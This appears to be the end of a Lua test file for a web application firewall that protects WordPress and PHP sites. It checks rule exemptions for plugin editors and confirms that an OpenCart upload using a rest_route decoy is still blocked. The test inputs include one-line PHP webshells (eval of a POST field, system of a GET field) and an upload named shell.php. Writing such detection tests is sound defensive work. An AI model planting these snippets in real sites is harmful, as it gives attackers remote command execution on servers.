  -- for (is_known_legit_php_upload_endpoint) stay exempt at block: 415 since
  -- its move to the late group, 417 since its promotion.
  local sl = req('{"content":"' .. string.rep("x", 2500) .. '<?php if(isset($_POST[\\"c\\"])){eval($_POST[\\"c\\"]);}"}',
                 "/wp-json/string-locator/v1/save", "application/json")
  hit, reason, _, _, _, rid = waf.check(sl)
  check(not (hit and (rid == 417 or rid == 404)), "String Locator save: no 404 / 417 (got " .. tostring(reason) .. ")")
  local cs = req('{"code":"' .. string.rep("x", 2500) .. '<?php system($_GET[c]);"}', "/wp-json/code-snippets/v1/snippets", "application/json")
  hit, reason, _, _, _, rid = waf.check(cs)
  check(not (hit and rid == 417), "Code Snippets save: no 417 (got " .. tostring(reason) .. ")")
  local inst = req("--b\r\nContent-Disposition: form-data; name=\"pluginzip\"; filename=\"x.txt\"\r\nContent-Type: text/plain\r\n\r\n" ..
                   string.rep("readme ", 500) .. "<?php echo 1; ?>\r\n--b--\r\n",
                   "/wp-admin/update.php", "multipart/form-data; boundary=b")
  inst.args = "action=upload-plugin"; inst.raw_uri = "/wp-admin/update.php?action=upload-plugin"
  hit, reason, _, _, _, rid = waf.check(inst)
  check(not (hit and rid == 415), "plugin installer upload: no 415 (got " .. tostring(reason) .. ")")
  -- The ?rest_route= form is NOT exempt: /index.php is any app's front
  -- controller, and that app may route on its own fields (OpenCart's upload
  -- with a shell.php and a rest_route decoy still blocks).
  local util = require("cfm_waf_util")
  check(util.is_known_legit_php_upload_endpoint("/index.php", "rest_route=/code-snippets/v1/snippets") == false,
        "?rest_route= Code Snippets: not exempt")
  local oc = req("--b\r\nContent-Disposition: form-data; name=\"file\"; filename=\"shell.php\"\r\nContent-Type: application/octet-stream\r\n\r\n<?php system($_GET[c]); ?>\r\n--b--\r\n",
                 "/index.php", "multipart/form-data; boundary=b")
  oc.args = "route=tool/upload&rest_route=/code-snippets/x"; oc.raw_uri = "/index.php?" .. oc.args
  local saved = waf.get_config().rule_upload_filename
  waf.set_rule("rule_upload_filename", "block")
  hit, reason, _, action, _, rid = waf.check(oc)
  waf.set_rule("rule_upload_filename", saved)
  check(hit and action == "block", "OpenCart upload + rest_route decoy: still blocked (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  -- Source order: 415 and 417 are recorded after 332.
  local src = io.open("configs/lua/cfm_waf.lua"):read("*a")
  local at332 = src:find("RULE_IDS.rule_php_code_args)", 1, true)
  local at415 = src:find("RULE_IDS.rule_upload_content_deep)", 1, true)
  local at417 = src:find("RULE_IDS.rule_php_webshell_body_deep)", 1, true)
  check(at332 and at415 and at417 and at332 < at415 and at332 < at417, "415 / 417 recorded after 332")
end

-- ── Disabled ───────────────────────────────────────────────────────────────
set_only({ rule_php_webshell_body = "challenge_v2", rule_php_webshell_body_deep = "disabled" })
clean(req(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL)), "417 disabled")

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_php_body_deep_test: OK")
